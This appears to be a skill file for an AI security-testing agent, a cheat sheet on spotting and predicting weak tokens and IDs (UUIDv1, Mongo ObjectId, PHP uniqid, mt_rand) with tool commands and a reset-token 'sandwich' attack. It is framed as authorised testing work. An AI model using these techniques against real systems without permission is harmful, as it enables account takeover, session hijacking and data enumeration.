---
name: insecure-randomness
description: "Predictable token/ID testing. Use when a security value (reset token, session id, API key, object id) looks time-based or sequential: UUIDv1, Mongo ObjectId, uniqid, mt_rand."
metadata:
  user-invocable: "true"
---

# Insecure Randomness

## Shortcut
Identify the generator from the token's shape, then predict/reconstruct it. UUIDv1 = time+MAC (predictable), Mongo ObjectId = time + a random value per process + a counter (neighbours differ little), `uniqid()` = the time in microseconds, PHP `mt_rand()` = its seed can be found from outputs. For time-based reset tokens, use the sandwich attack (reset-tolkien) to bracket the generation time.

## Detection
- UUID: 3rd group starts with `1` = v1 (time-based, attackable); `6` = like v1 in another order; `4` = random; `7` = a readable time and then 74 random bits: both not guessable. `3`/`5` = a hash of a name: compute it if the name is an email or a user id.
- 24-hex = Mongo ObjectId; `[8hex][5hex]` = PHP `uniqid`; plain integers from PHP may be `mt_rand`.
- False positives: v4 UUIDs, CSPRNG output, or HMAC'd tokens are not predictable — don't burn time on them. Confirm low entropy first.

## Payloads
UUIDv1 predict (needs one sample + rough time):
```ps1
guidtool -i 95f6e264-bb00-11ec-8833-00155d01ef00    # extract time/MAC/clockseq
guidtool <uuid> -t '2021-11-17 18:03:17' -p 10000   # generate candidates
```
Mongo ObjectId (sequential -> IDOR):
```ps1
./mongo-objectid-predict 5ae9b90a2c144b9def01ec37
```
PHP uniqid reverse (timestamp):
```py
def rev(v): return int(v[:8],16)+int(v[8:],16)/1e6   # 6659cea087cd6 -> ts
```
mt_rand seed (the first value and the one 227 calls later, unscaled, from one process; else try seeds with php_mt_seed):
```ps1
./reverse_mt_rand.py 712530069 674417379 123 1     # ambionics/mt_rand-reverse
```

## Bypasses
- Reset token = time-based: capture your own token + server `Date`, then sandwich it. All three are yours: ask for alice, for bob, for alice again within a second. Bob's token lies between: how many values are left, and does the limit allow that many tries?
```ps1
reset-tolkien sandwich 660430516ffcf -bt <before_ts> -et <after_ts> --token-format=uniqid
```

## Escalation & Impact
- Predict a victim's password-reset token -> 0-click ATO. Predict session id -> session hijack. Sequential ObjectId -> IDOR/data enumeration.
- Proof: your second account's token, worked out without reading its mail, and accepted.
- Do not report: an id that can be guessed but opens nothing (then it is no secret), v4 and v7 UUIDs, a readable time in an id.

## Tools
- [guidtool](https://github.com/intruder-io/guidtool), [mongo-objectid-predict](https://github.com/andresriancho/mongo-objectid-predict), [mt_rand-reverse](https://github.com/ambionics/mt_rand-reverse), [reset-tolkien](https://github.com/AethliosIK/reset-tolkien).

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Randomness
- https://www.intruder.io/research/in-guid-we-trust
